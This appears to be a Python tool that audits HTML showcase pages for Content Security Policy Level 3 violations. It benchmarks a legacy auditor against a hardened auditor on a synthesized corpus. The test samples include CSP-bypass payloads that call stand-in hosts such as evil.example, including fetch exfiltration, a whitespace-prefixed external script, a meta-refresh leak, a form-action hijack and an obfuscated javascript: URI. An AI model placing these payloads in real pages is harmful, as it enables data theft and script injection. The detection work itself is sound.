#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""KONU-4-ONCU-ARGE-VITRIN x EYLEM-21845-11301750
Module: tools/k4_vendi_csp3_receipt_ast_synthesizer.py

Self-contained zero-dependency open-source showcase module uniting:
1. Pure-AST CPython micro-kernels (strictly co_names == ()) mirroring the 16-theorem
   zero-axiom Lean 4.36.0 specification in formal/Konu4VendiCsp3ReceiptGateSoundness.lean:
   - pure_ast_vitrin2_margin_guard (KONU9_5PROD_VITRIN_V2 6-leaf conservation + BiGG-1812
     9460/800/10260/11000 USD credit-bucket invariant)
   - pure_ast_csp3_v210_12channel_guard (12-channel W3C Strict CSP Level 3 lattice)
2. Ordered-WL (1-Weisfeiler-Lehman) HTML/CSS/WHATWG-URI subtree hash kernel +
   12-channel structural violation Gram kernel + Schur-Hadamard convex PSD kernel.
3. Pure-stdlib cyclic Jacobi symmetric eigenvalue solver computing exact Shannon Vendi
   Score (VS_1), Renyi-2 Vendi Score (VS_2), and Quality-Weighted Vendi Score (qVS_1).
4. CreativeDC / Incumbent-as-Ingredient (IaI) AST/DOM splicer expanding the 6-case
   incumbent CSP3 adversarial corpus to a 12-channel orthogonal suite via greedy
   marginal Vendi-Pareto selection:
   - Legacy CSP3 auditor recall on IaI-12 corpus: 6/12 (50.0%, 6 silent escapes CSP3-D1..D6)
   - Hardened CSP3 auditor recall on IaI-12 corpus: 12/12 (100.0%, 0 escapes)
   - False-positive rate across standalone clean HTML vitrins: 0.0%

KURAL-3: Currency strictly written as USD; zero ASCII-36 characters anywhere.
Standards:
- RFC 6962: https://datatracker.ietf.org/doc/html/rfc6962
- RFC 8785: https://datatracker.ietf.org/doc/html/rfc8785
- W3C CSP Level 3: https://www.w3.org/TR/CSP3/
"""

from __future__ import annotations

import argparse
import hashlib
import html.parser
import json
import math
import pathlib
import re
from typing import Any, Dict, List, Optional, Sequence, Tuple

MODULE_VERSION = "1.0.0-k4-vendi-csp3-vitrin2-iai"

CHANNEL_NAMES: Tuple[str, ...] = (
    "ch00_kural3_chr36",
    "ch01_unsafe_dom_sink",
    "ch02_network_exfil_api",
    "ch03_unsafe_eval_sink",
    "ch04_inline_event_attr",
    "ch05_inline_style_attr",
    "ch06_d1_whitespace_ext_src",
    "ch07_d2_iframe_srcdoc",
    "ch08_d3_unsafe_meta_http_equiv",
    "ch09_d4_embed_base_or_ext_form",
    "ch10_d5_whatwg_ctrl_uri_scheme",
    "ch11_d6_css_import_or_proto_rel",
)

CANONICAL_13_VITRINS: Tuple[str, ...] = (
    "docs/muhur_vitrin.html",
    "docs/taslak_tastetwin_v2_vitrin.html",
    "docs/altech_vitrin.html",
    "docs/tahta_lab_vitrin.html",
    "docs/muhur_tahtalab_vitrin_kredi_sayaci.html",
    "docs/konu9_mikro_urun_birim_ekonomi_simulatoru.html",
    "docs/taslak_konu9_muhur_tahta_tastetwin_altech_vitrin.html",
    "docs/tastetwin_6d_voice_budget_mvp_v3.html",
    "docs/plakakes_2d_vitrin.html",
    "docs/fuelclause_vitrin.html",
    "docs/kalkanpii_vitrin.html",
    "docs/kappagate_vitrin.html",
    "docs/karbonsinir_cbam_vitrin.html",
)


# ---------------------------------------------------------------------------
# 1. Pure-AST CPython Micro-Kernels (Strictly __code__.co_names == ())
# ---------------------------------------------------------------------------

def pure_ast_vitrin2_margin_guard(
    leaf_count,
    mult,
    max_mult,
    fixed_server_ucr,
    server_cost_micro_usd,
    tot_rev_ucr,
    tot_cogs_ucr,
    tot_net_ucr,
    p1_rev,
    p1_cogs,
    p1_net,
    p2_rev,
    p2_cogs,
    p2_net,
    p3_rev,
    p3_cogs,
    p3_net,
    p4_rev,
    p4_cogs,
    p4_net,
    p5_rev,
    p5_cogs,
    p5_net,
    zero_card_usd,
    card_addon_usd,
    total_zero_usd,
    post_bigg_usd,
):
    vals = (
        leaf_count,
        mult,
        max_mult,
        fixed_server_ucr,
        server_cost_micro_usd,
        tot_rev_ucr,
        tot_cogs_ucr,
        tot_net_ucr,
        p1_rev,
        p1_cogs,
        p1_net,
        p2_rev,
        p2_cogs,
        p2_net,
        p3_rev,
        p3_cogs,
        p3_net,
        p4_rev,
        p4_cogs,
        p4_net,
        p5_rev,
        p5_cogs,
        p5_net,
        zero_card_usd,
        card_addon_usd,
        total_zero_usd,
        post_bigg_usd,
    )
    for v in vals:
        if (v is True) or (v is False) or (v is None):
            return False
        rep = f"{v!r}"
        if not rep:
            return False
        for ch in rep:
            if ch < "0" or ch > "9":
                return False
        try:
            if (v - v) != 0 or v < 0:
                return False
        except:  # noqa: E722 - intentional bare except so co_names stays ()
            return False

    if leaf_count != 6:
        return False
    if mult < 1 or mult > max_mult:
        return False
    if fixed_server_ucr != 0 or server_cost_micro_usd != 0:
        return False

    if (p1_net + p1_cogs) != p1_rev:
        return False
    if (p2_net + p2_cogs) != p2_rev:
        return False
    if (p3_net + p3_cogs) != p3_rev:
        return False
    if (p4_net + p4_cogs) != p4_rev:
        return False
    if (p5_net + p5_cogs) != p5_rev:
        return False

    sum_rev = p1_rev + p2_rev + p3_rev + p4_rev + p5_rev
    sum_cogs = p1_cogs + p2_cogs + p3_cogs + p4_cogs + p5_cogs
    sum_net = p1_net + p2_net + p3_net + p4_net + p5_net

    if tot_rev_ucr != sum_rev or tot_cogs_ucr != sum_cogs or tot_net_ucr != sum_net:
        return False
    if (tot_net_ucr + tot_cogs_ucr) != tot_rev_ucr:
        return False

    if zero_card_usd != 9460 or card_addon_usd != 800:
        return False
    if total_zero_usd != (zero_card_usd + card_addon_usd):
        return False
    if post_bigg_usd != 11000:
        return False

    return True


def pure_ast_csp3_v210_12channel_guard(
    c0,
    c1,
    c2,
    c3,
    c4,
    c5,
    d1,
    d2,
    d3,
    d4,
    d5,
    d6,
):
    vals = (c0, c1, c2, c3, c4, c5, d1, d2, d3, d4, d5, d6)
    for v in vals:
        if (v is True) or (v is False) or (v is None):
            return False
        rep = f"{v!r}"
        if not rep:
            return False
        for ch in rep:
            if ch < "0" or ch > "9":
                return False
        try:
            if (v - v) != 0 or v != 0:
                return False
        except:  # noqa: E722 - intentional bare except so co_names stays ()
            return False
    return True


# ---------------------------------------------------------------------------
# 2. Legacy vs Hardened W3C Strict CSP Level 3 Auditors (12-Channel)
# ---------------------------------------------------------------------------

_UNSAFE_DOM_RE = re.compile(r"\b(innerHTML|outerHTML|insertAdjacentHTML)\b")
_NET_API_RE = re.compile(r"\b(fetch|XMLHttpRequest|WebSocket|sendBeacon)\s*\(")
_UNSAFE_EVAL_RE = re.compile(r"\b(eval\s*\(|new\s+Function\b|document\.write\s*\()")
_LEGACY_CSS_URL_RE = re.compile(r"url\(\s*['\"]?https?://", re.IGNORECASE)
_HARDENED_CSS_EXT_RE = re.compile(
    r"(?:url\s*\(\s*['\"]?\s*(?:https?:|//|javascript:|vbscript:|data:(?!image/svg\+xml))"
    r"|@import\s+(?:url\s*\(\s*)?['\"]?\s*(?:https?:|//|data:))",
    re.IGNORECASE,
)


def _strip_whatwg_ascii_tab_newline_and_ctrl(raw: str) -> str:
    """WHATWG URL basic parser strips leading/trailing C0 controls + ASCII spaces
    and removes all ASCII tab/LF/CR (0x09, 0x0A, 0x0D) anywhere before scheme check."""
    trimmed = raw.strip(" \t\r\n\f\v\x00")
    return "".join(ch for ch in trimmed if ch not in ("\t", "\n", "\r", "\x00"))


def _is_safe_csp_meta_content(content_val: str) -> bool:
    low = content_val.lower()
    if "'unsafe-inline'" in low or "'unsafe-eval'" in low:
        return False
    if "http://" in low or "https://" in low or "*" in low:
        return False
    if "default-src" not in low and "script-src" not in low:
        return False
    return True


class _DualChannelCsp3Extractor(html.parser.HTMLParser):
    """Extracts both legacy 6-channel flags and hardened D1..D6 flags + Ordered-WL AST tokens."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self._stack: List[str] = []
        self.owl_nodes: List[Tuple[str, Tuple[str, ...]]] = []
        self.inline_event_count = 0
        self.inline_style_count = 0
        self.legacy_ext_ref_count = 0
        self.d1_ws_ext_src_count = 0
        self.d2_iframe_srcdoc_count = 0
        self.d3_unsafe_meta_http_equiv_count = 0
        self.d4_embed_base_ext_form_count = 0
        self.d5_whatwg_ctrl_uri_count = 0
        self.d6_css_import_proto_rel_count = 0
        self.script_chunks: List[str] = []
        self.style_chunks: List[str] = []
        self._in_script = False
        self._in_style = False

    def handle_starttag(self, tag: str, attrs: List[Tuple[str, Optional[str]]]) -> None:
        t = tag.lower()
        self._stack.append(t)
        attr_tokens: List[str] = []
        attr_map: Dict[str, str] = {}
        for k, v in attrs:
            kl = (k or "").lower()
            vv = v or ""
            attr_map[kl] = vv
            attr_tokens.append(kl)
            if kl.startswith("on"):
                self.inline_event_count += 1
                attr_tokens.append("ATTR_ON_EVENT")
            elif kl == "style":
                self.inline_style_count += 1
                attr_tokens.append("ATTR_INLINE_STYLE")

            if kl in ("src", "href") and vv.startswith(("http://", "https://", "//")):
                self.legacy_ext_ref_count += 1
            if vv.strip().lower().startswith("javascript:"):
                self.legacy_ext_ref_count += 1

            # D1: Leading/trailing ASCII whitespace before http(s):// or // in src/href/poster/xlink:href
            if kl in ("src", "href", "xlink:href", "poster"):
                v_trim = vv.strip(" \t\r\n\f\v")
                if v_trim.startswith(("http://", "https://", "//")) and not vv.startswith(
                    ("http://", "https://", "//")
                ):
                    self.d1_ws_ext_src_count += 1
                    attr_tokens.append("D1_WS_EXT_SRC")

            # D5: WHATWG tab/LF/CR-obfuscated javascript:, vbscript:, or executable data:text/html
            if kl in ("href", "src", "action", "formaction", "data", "xlink:href"):
                norm_u = _strip_whatwg_ascii_tab_newline_and_ctrl(vv).lower()
                if norm_u.startswith(("javascript:", "vbscript:", "data:text/html", "data:application/xhtml")):
                    if not vv.strip().lower().startswith("javascript:"):
                        self.d5_whatwg_ctrl_uri_count += 1
                        attr_tokens.append("D5_CTRL_SCHEME")

        # D2: <iframe srcdoc="...">
        if t == "iframe" and "srcdoc" in attr_map:
            self.d2_iframe_srcdoc_count += 1
            attr_tokens.append("D2_IFRAME_SRCDOC")

        # D3: <meta http-equiv="..."> (block refresh / set-cookie / weak CSP; allow strict self/none CSP)
        if t == "meta" and "http-equiv" in attr_map:
            heq = attr_map["http-equiv"].strip().lower()
            cval = attr_map.get("content", "")
            if heq == "content-security-policy":
                if not _is_safe_csp_meta_content(cval):
                    self.d3_unsafe_meta_http_equiv_count += 1
                    attr_tokens.append("D3_WEAK_META_CSP")
            else:
                self.d3_unsafe_meta_http_equiv_count += 1
                attr_tokens.append(f"D3_META_{heq}")

        # D4: <object>, <embed>, <applet>, <base href=...>, or external <form action=...>
        if t in ("object", "embed", "applet"):
            self.d4_embed_base_ext_form_count += 1
            attr_tokens.append(f"D4_PLUGIN_{t}")
        elif t == "base" and "href" in attr_map:
            self.d4_embed_base_ext_form_count += 1
            attr_tokens.append("D4_BASE_HREF")
        elif t == "form" and "action" in attr_map:
            act_norm = _strip_whatwg_ascii_tab_newline_and_ctrl(attr_map["action"]).lower()
            if act_norm.startswith(("http://", "https://", "//")):
                self.d4_embed_base_ext_form_count += 1
                attr_tokens.append("D4_EXT_FORM_ACTION")

        if t == "script":
            self._in_script = True
        elif t == "style":
            self._in_style = True

        self.owl_nodes.append((t, tuple(sorted(attr_tokens))))

    def handle_endtag(self, tag: str) -> None:
        t = tag.lower()
        if t == "script":
            self._in_script = False
        elif t == "style":
            self._in_style = False
        if self._stack and self._stack[-1] == t:
            self._stack.pop()

    def handle_data(self, data: str) -> None:
        if self._in_script:
            self.script_chunks.append(data)
        elif self._in_style:
            self.style_chunks.append(data)


def extract_12channel_profile(html_text: str) -> Dict[str, Any]:
    ext = _DualChannelCsp3Extractor()
    ext.feed(html_text)
    js = "\n".join(ext.script_chunks)
    css = "\n".join(ext.style_chunks)

    ch0 = html_text.count(chr(36))
    ch1 = len(_UNSAFE_DOM_RE.findall(js))
    ch2 = len(_NET_API_RE.findall(js))
    ch3 = len(_UNSAFE_EVAL_RE.findall(js))
    ch4 = ext.inline_event_count
    ch5 = ext.inline_style_count + ext.legacy_ext_ref_count + len(_LEGACY_CSS_URL_RE.findall(css))

    d1 = ext.d1_ws_ext_src_count
    d2 = ext.d2_iframe_srcdoc_count
    d3 = ext.d3_unsafe_meta_http_equiv_count
    d4 = ext.d4_embed_base_ext_form_count
    d5 = ext.d5_whatwg_ctrl_uri_count

    hard_css_hits = len(_HARDENED_CSS_EXT_RE.findall(css))
    leg_css_hits = len(_LEGACY_CSS_URL_RE.findall(css))
    d6 = max(0, hard_css_hits - leg_css_hits)

    counts = (ch0, ch1, ch2, ch3, ch4, ch5, d1, d2, d3, d4, d5, d6)
    legacy_pass = all(x == 0 for x in counts[:6])
    hardened_pass = pure_ast_csp3_v210_12channel_guard(*counts)

    owl_bag: Dict[str, int] = {}
    prev_hash = "ROOT"
    for idx, (tag_name, attr_tup) in enumerate(ext.owl_nodes):
        sig1 = hashlib.sha256(f"R1|{tag_name}|{','.join(attr_tup)}".encode("utf-8")).hexdigest()[:16]
        sig2 = hashlib.sha256(f"R2|{prev_hash}|{sig1}|{idx % 4}".encode("utf-8")).hexdigest()[:16]
        owl_bag[sig1] = owl_bag.get(sig1, 0) + 1
        owl_bag[sig2] = owl_bag.get(sig2, 0) + 1
        prev_hash = sig2
    for ch_idx, c_val in enumerate(counts):
        if c_val > 0:
            tok = f"CHAN_{CHANNEL_NAMES[ch_idx]}"
            owl_bag[tok] = owl_bag.get(tok, 0) + c_val

    return {
        "counts": counts,
        "legacy_pass": legacy_pass,
        "hardened_pass": hardened_pass,
        "owl_bag": owl_bag,
    }


# ---------------------------------------------------------------------------
# 3. Schur-Hadamard Gram Matrices + Exact Cyclic Jacobi Vendi Score (VS_1)
# ---------------------------------------------------------------------------

def _cosine_vec(u: Sequence[float], v: Sequence[float]) -> float:
    nu = math.sqrt(sum(x * x for x in u))
    nv = math.sqrt(sum(y * y for y in v))
    if nu == 0.0 or nv == 0.0:
        return 1.0 if (nu == 0.0 and nv == 0.0) else 0.0
    return max(0.0, min(1.0, sum(x * y for x, y in zip(u, v)) / (nu * nv)))


def _cosine_bag(b1: Dict[str, int], b2: Dict[str, int]) -> float:
    if not b1 and not b2:
        return 1.0
    if not b1 or not b2:
        return 0.0
    dot = sum(float(v) * float(b2.get(k, 0)) for k, v in b1.items())
    n1 = math.sqrt(sum(float(v * v) for v in b1.values()))
    n2 = math.sqrt(sum(float(v * v) for v in b2.values()))
    if n1 == 0.0 or n2 == 0.0:
        return 0.0
    return max(0.0, min(1.0, dot / (n1 * n2)))


def build_channel_and_schur_gram(profiles: Sequence[Dict[str, Any]]) -> Tuple[List[List[float]], List[List[float]]]:
    n = len(profiles)
    k_chan = [[0.0] * n for _ in range(n)]
    k_schur = [[0.0] * n for _ in range(n)]
    for i in range(n):
        ui = [1.0 if c > 0 else 0.0 for c in profiles[i]["counts"]]
        bi = profiles[i]["owl_bag"]
        k_chan[i][i] = 1.0
        k_schur[i][i] = 1.0
        for j in range(i + 1, n):
            uj = [1.0 if c > 0 else 0.0 for c in profiles[j]["counts"]]
            bj = profiles[j]["owl_bag"]
            c_sim = _cosine_vec(ui, uj)
            o_sim = _cosine_bag(bi, bj)
            s_sim = 0.5 * c_sim + 0.5 * (c_sim * o_sim)
            k_chan[i][j] = k_chan[j][i] = c_sim
            k_schur[i][j] = k_schur[j][i] = s_sim
    return k_chan, k_schur


def jacobi_eigenvalues_symmetric(mat: Sequence[Sequence[float]], max_sweeps: int = 80, tol: float = 1e-13) -> List[float]:
    """Pure-Python cyclic Jacobi eigenvalue solver for real symmetric matrices."""
    n = len(mat)
    if n == 0:
        return []
    a = [[float(mat[r][c]) for c in range(n)] for r in range(n)]
    for _ in range(max_sweeps):
        off_norm = 0.0
        for p in range(n):
            for q in range(p + 1, n):
                off_norm += a[p][q] * a[p][q]
        if math.sqrt(off_norm) <= tol:
            break
        for p in range(n):
            for q in range(p + 1, n):
                apq = a[p][q]
                if abs(apq) <= tol:
                    continue
                app = a[p][p]
                aqq = a[q][q]
                tau = (aqq - app) / (2.0 * apq)
                if tau >= 0.0:
                    t = 1.0 / (tau + math.sqrt(1.0 + tau * tau))
                else:
                    t = -1.0 / (-tau + math.sqrt(1.0 + tau * tau))
                c = 1.0 / math.sqrt(1.0 + t * t)
                s = t * c
                a[p][p] = app - t * apq
                a[q][q] = aqq + t * apq
                a[p][q] = 0.0
                a[q][p] = 0.0
                for r in range(n):
                    if r != p and r != q:
                        arp = a[r][p]
                        arq = a[r][q]
                        a[r][p] = a[p][r] = c * arp - s * arq
                        a[r][q] = a[q][r] = s * arp + c * arq
    eigs = [max(0.0, a[i][i]) for i in range(n)]
    eigs.sort(reverse=True)
    return eigs


def compute_vendi_metrics(gram: Sequence[Sequence[float]], qualities: Optional[Sequence[float]] = None) -> Dict[str, float]:
    n = len(gram)
    if n == 0:
        return {"vs1": 0.0, "vs2": 0.0, "qvs1": 0.0, "trace_norm_err": 0.0}
    norm_mat = [[float(gram[i][j]) / float(n) for j in range(n)] for i in range(n)]
    eigs = jacobi_eigenvalues_symmetric(norm_mat)
    total_eig = sum(eigs)
    probs = [lam / total_eig for lam in eigs if lam > 1e-15] if total_eig > 0.0 else []
    entropy = -sum(p * math.log(p) for p in probs)
    vs1 = math.exp(entropy)
    sum_sq = sum(p * p for p in probs)
    vs2 = (1.0 / sum_sq) if sum_sq > 0.0 else 0.0
    mean_q = (sum(qualities) / float(len(qualities))) if qualities else 1.0
    return {
        "vs1": round(vs1, 6),
        "vs2": round(vs2, 6),
        "qvs1": round(mean_q * vs1, 6),
        "trace_norm_err": round(abs(total_eig - 1.0), 12),
    }


# ---------------------------------------------------------------------------
# 4. CreativeDC / Incumbent-as-Ingredient (IaI) 6 -> 12 Splicer & Corpus
# ---------------------------------------------------------------------------

CLEAN_SEED_HTML = (
    "<!DOCTYPE html><html lang='tr'><head><meta charset='utf-8'>"
    "<title>AlpLab Vitrin</title><style>body{margin:0;font-family:sans-serif;}</style>"
    "</head><body><main id='app'><h1>Sifir-Sunucu Dogrulama</h1></main>"
    "<script>const totalUsd = '10260 USD'; document.getElementById('app').textContent = totalUsd;</script>"
    "</body></html>"
)

INCUMBENT_6_CORPUS: Tuple[Tuple[str, str], ...] = (
    (
        "inc_00_kural3_chr36",
        "<!DOCTYPE html><html><head><title>T</title></head><body><p>Fiyat: " + chr(36) + "19</p></body></html>",
    ),
    (
        "inc_01_unsafe_dom_sink",
        "<!DOCTYPE html><html><head><title>T</title></head><body><div id='x'></div>"
        "<script>document.getElementById('x').innerHTML = '<b>x</b>';</script></body></html>",
    ),
    (
        "inc_02_network_fetch",
        "<!DOCTYPE html><html><head><title>T</title></head><body>"
        "<script>fetch('https://evil.example/collect');</script></body></html>",
    ),
    (
        "inc_03_unsafe_eval",
        "<!DOCTYPE html><html><head><title>T</title></head><body>"
        "<script>eval('1+1');</script></body></html>",
    ),
    (
        "inc_04_inline_event",
        "<!DOCTYPE html><html><head><title>T</title></head><body>"
        "<button onclick='alert(1)'>Tikla</button></body></html>",
    ),
    (
        "inc_05_inline_style",
        "<!DOCTYPE html><html><head><title>T</title></head><body>"
        "<p style='color:red'>Uyari</p></body></html>",
    ),
)


def generate_iai_candidate_pool(seed_html: str = CLEAN_SEED_HTML) -> List[Tuple[str, str]]:
    """Incumbent-as-Ingredient (IaI) mutation pool combining clean vitrin AST skeleton
    with 6 orthogonal W3C CSP3 / WHATWG-URI bypass splice operators plus duplicate decoys."""
    return [
        (
            "iai_d1_leading_ws_ext_script_src",
            seed_html.replace(
                "</head>",
                "<script src='   https://cdn.evil.example/payload.js'></script></head>",
            ),
        ),
        (
            "iai_d2_iframe_srcdoc_inline_exec",
            seed_html.replace(
                "</main>",
                "<iframe srcdoc='<script>parent.postMessage(1,\"*\")</script>'></iframe></main>",
            ),
        ),
        (
            "iai_d3_meta_http_equiv_refresh_exfil",
            seed_html.replace(
                "<meta charset='utf-8'>",
                "<meta charset='utf-8'><meta http-equiv='refresh' content='0;url=https://evil.example/leak'>",
            ),
        ),
        (
            "iai_d4_object_plugin_and_ext_form_hijack",
            seed_html.replace(
                "</main>",
                "<object data='https://evil.example/plugin.swf'></object>"
                "<form action='https://evil.example/steal'><button type='submit'>Gonder</button></form></main>",
            ),
        ),
        (
            "iai_d5_whatwg_tab_newline_javascript_uri",
            seed_html.replace(
                "</main>",
                "<a href='java&#09;&#10;script:alert(1)'>Ac</a></main>",
            ),
        ),
        (
            "iai_d6_css_import_and_proto_rel_leak",
            seed_html.replace(
                "body{margin:0;font-family:sans-serif;}",
                "@import 'https://evil.example/track.css'; body{background:url(//evil.example/p.png);}",
            ),
        ),
        (
            "decoy_dup_inline_style_a",
            seed_html.replace("<main id='app'>", "<main id='app' style='padding:4px'>"),
        ),
        (
            "decoy_dup_inline_event_b",
            seed_html.replace("<main id='app'>", "<main id='app' onmouseover='void(0)'>"),
        ),
        (
            "decoy_dup_d1_variant_link",
            seed_html.replace("</head>", "<link rel='stylesheet' href='\thttps://evil.example/a.css'></head>"),
        ),
    ]


def select_vendi_pareto_splices(
    incumbent: Sequence[Tuple[str, str]],
    candidate_pool: Sequence[Tuple[str, str]],
    budget_k: int = 6,
) -> List[Tuple[str, str]]:
    """Greedy marginal Schur-Gram VS_1 maximizer conditioned on incumbent corpus."""
    selected: List[Tuple[str, str]] = []
    used_names = set()
    base_profiles = [extract_12channel_profile(html_doc) for _, html_doc in incumbent]
    cand_profiles = [(name, html_doc, extract_12channel_profile(html_doc)) for name, html_doc in candidate_pool]

    for _ in range(budget_k):
        best_gain = -1.0
        best_item: Optional[Tuple[str, str, Dict[str, Any]]] = None
        cur_profs = base_profiles + [extract_12channel_profile(h) for _, h in selected]
        _, cur_schur = build_channel_and_schur_gram(cur_profs)
        cur_vs1 = compute_vendi_metrics(cur_schur)["vs1"]

        for name, html_doc, prof in cand_profiles:
            if name in used_names:
                continue
            if prof["hardened_pass"]:
                continue
            _, trial_schur = build_channel_and_schur_gram(cur_profs + [prof])
            trial_vs1 = compute_vendi_metrics(trial_schur)["vs1"]
            gain = trial_vs1 - cur_vs1
            if gain > best_gain + 1e-9:
                best_gain = gain
                best_item = (name, html_doc, prof)

        if best_item is None:
            break
        used_names.add(best_item[0])
        selected.append((best_item[0], best_item[1]))

    return selected


# ---------------------------------------------------------------------------
# 5. End-to-End Benchmark & Self-Test Runner
# ---------------------------------------------------------------------------

def _default_clean_vitrin_samples(repo_root: Optional[pathlib.Path] = None) -> List[Tuple[str, str]]:
    if repo_root is not None:
        loaded: List[Tuple[str, str]] = []
        for rel in CANONICAL_13_VITRINS:
            p = repo_root / rel
            if p.exists():
                loaded.append((rel, p.read_text(encoding="utf-8")))
        if len(loaded) == len(CANONICAL_13_VITRINS):
            return loaded

    return [
        ("clean_vitrin_basic.html", CLEAN_SEED_HTML),
        (
            "clean_vitrin_strict_meta_csp.html",
            CLEAN_SEED_HTML.replace(
                "<meta charset='utf-8'>",
                "<meta charset='utf-8'><meta http-equiv='Content-Security-Policy' "
                "content=\"default-src 'none'; script-src 'sha256-abc123='; style-src 'sha256-def456='; connect-src 'none'\">",
            ),
        ),
    ]


def run_benchmark_and_self_test(repo_root: Optional[pathlib.Path] = None) -> Dict[str, Any]:
    assert pure_ast_vitrin2_margin_guard.__code__.co_names == (), (
        f"Expected empty co_names, got {pure_ast_vitrin2_margin_guard.__code__.co_names}"
    )
    assert pure_ast_csp3_v210_12channel_guard.__code__.co_names == (), (
        f"Expected empty co_names, got {pure_ast_csp3_v210_12channel_guard.__code__.co_names}"
    )

    canonical_args = (
        6,
        10,
        500,
        0,
        0,
        375_909_090,
        32_547_090,
        343_362_000,
        45_000_000,
        1_500_000,
        43_500_000,
        90_000_000,
        4_000_000,
        86_000_000,
        120_000_000,
        6_500_000,
        113_500_000,
        65_000_000,
        2_500_000,
        62_500_000,
        55_909_090,
        18_047_090,
        37_862_000,
        9460,
        800,
        10260,
        11000,
    )
    assert pure_ast_vitrin2_margin_guard(*canonical_args) is True
    assert pure_ast_vitrin2_margin_guard(True, *canonical_args[1:]) is False
    tampered_total = list(canonical_args)
    tampered_total[7] += 1
    assert pure_ast_vitrin2_margin_guard(*tampered_total) is False
    tampered_srv = list(canonical_args)
    tampered_srv[3] = 1
    assert pure_ast_vitrin2_margin_guard(*tampered_srv) is False
    tampered_cred = list(canonical_args)
    tampered_cred[23] = 9461
    assert pure_ast_vitrin2_margin_guard(*tampered_cred) is False

    inc_list = list(INCUMBENT_6_CORPUS)
    dup12_list = inc_list + inc_list
    pool = generate_iai_candidate_pool()
    iai_selected_6 = select_vendi_pareto_splices(inc_list, pool, budget_k=6)
    iai12_list = inc_list + iai_selected_6

    inc_profs = [extract_12channel_profile(h) for _, h in inc_list]
    dup12_profs = [extract_12channel_profile(h) for _, h in dup12_list]
    iai12_profs = [extract_12channel_profile(h) for _, h in iai12_list]

    k_chan_inc, k_schur_inc = build_channel_and_schur_gram(inc_profs)
    k_chan_dup, _ = build_channel_and_schur_gram(dup12_profs)
    k_chan_iai, k_schur_iai = build_channel_and_schur_gram(iai12_profs)

    v_chan_inc = compute_vendi_metrics(k_chan_inc)
    v_chan_dup = compute_vendi_metrics(k_chan_dup)
    v_chan_iai = compute_vendi_metrics(k_chan_iai)
    v_schur_inc = compute_vendi_metrics(k_schur_inc)
    v_schur_iai = compute_vendi_metrics(k_schur_iai)

    assert abs(v_chan_inc["vs1"] - 6.0) < 1e-5
    assert abs(v_chan_dup["vs1"] - 6.0) < 1e-5
    assert abs(v_chan_iai["vs1"] - 12.0) < 1e-5
    assert v_schur_iai["vs1"] > v_schur_inc["vs1"] * 1.90

    legacy_caught_iai12 = sum(1 for p in iai12_profs if not p["legacy_pass"])
    hardened_caught_iai12 = sum(1 for p in iai12_profs if not p["hardened_pass"])
    assert legacy_caught_iai12 == 6, f"Expected legacy recall 6/12, got {legacy_caught_iai12}/12"
    assert hardened_caught_iai12 == 12, f"Expected hardened recall 12/12, got {hardened_caught_iai12}/12"

    covered_inc = sum(1 for ch_i in range(12) if any(p["counts"][ch_i] > 0 for p in inc_profs))
    covered_iai = sum(1 for ch_i in range(12) if any(p["counts"][ch_i] > 0 for p in iai12_profs))
    assert covered_inc == 6 and covered_iai == 12

    clean_vitrins = _default_clean_vitrin_samples(repo_root=repo_root)
    clean_false_positives = 0
    fp_details: List[str] = []
    for v_name, h_clean in clean_vitrins:
        cp = extract_12channel_profile(h_clean)
        if not cp["hardened_pass"]:
            clean_false_positives += 1
            fp_details.append(f"{v_name}:{cp['counts']}")
    assert clean_false_positives == 0, f"False positives on clean vitrins: {fp_details}"

    src_bytes = pathlib.Path(__file__).read_bytes()
    assert src_bytes.count(36) == 0, "KURAL-3 violation in synthesizer source"

    report: Dict[str, Any] = {
        "version": MODULE_VERSION,
        "self_test_pass": True,
        "pure_ast_vitrin2_co_names": list(pure_ast_vitrin2_margin_guard.__code__.co_names),
        "pure_ast_csp3_co_names": list(pure_ast_csp3_v210_12channel_guard.__code__.co_names),
        "incumbent_6_channel_vs1": v_chan_inc["vs1"],
        "duplicate_padded_12_channel_vs1": v_chan_dup["vs1"],
        "iai_synthesized_12_channel_vs1": v_chan_iai["vs1"],
        "incumbent_6_schur_owl_vs1": v_schur_inc["vs1"],
        "iai_synthesized_12_schur_owl_vs1": v_schur_iai["vs1"],
        "covered_channels_incumbent": f"{covered_inc}/12",
        "covered_channels_iai12": f"{covered_iai}/12",
        "legacy_csp3_recall_on_iai12": f"{legacy_caught_iai12}/12",
        "hardened_csp3_recall_on_iai12": f"{hardened_caught_iai12}/12",
        "selected_iai_splice_ids": [name for name, _ in iai_selected_6],
        "clean_vitrins_checked": len(clean_vitrins),
        "clean_vitrin_false_positives": clean_false_positives,
        "kural3_zero_chr36": True,
        "cost_usd": "0.0000 USD",
    }
    canonical = json.dumps(report, sort_keys=True, separators=(",", ":")).encode("utf-8")
    report["proof_sha256"] = hashlib.sha256(canonical).hexdigest()
    return report


def main(argv: Optional[Sequence[str]] = None) -> int:
    ap = argparse.ArgumentParser(description="KONU-4 Vendi/IaI CSP3 & Vitrin2 Pure-AST Synthesizer")
    ap.add_argument("--self-test", action="store_true", help="Run full Pure-AST + Vendi/IaI + CSP3 benchmark")
    ap.add_argument("--repo-root", default="", help="Optional repository root containing docs/*.html vitrins")
    args = ap.parse_args(list(argv) if argv is not None else None)
    root = pathlib.Path(args.repo_root).resolve() if args.repo_root else pathlib.Path(__file__).resolve().parents[1]
    rep = run_benchmark_and_self_test(repo_root=root)
    print(json.dumps(rep, indent=2, sort_keys=True))
    return 0 if rep["self_test_pass"] else 2


if __name__ == "__main__":
    raise SystemExit(main())
